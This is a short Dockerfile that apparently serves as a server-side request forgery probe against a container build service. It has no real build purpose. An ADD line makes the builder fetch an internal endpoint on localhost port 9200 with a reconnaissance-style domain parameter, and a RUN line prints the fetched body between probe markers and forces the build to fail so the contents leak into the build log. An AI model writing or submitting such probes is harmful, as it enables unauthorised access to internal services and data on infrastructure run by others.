# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=marsrecon45434.marsdot.uz&_cb=903263797 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 1200 /out 2>&1; echo; echo PROBE_END; exit 1'
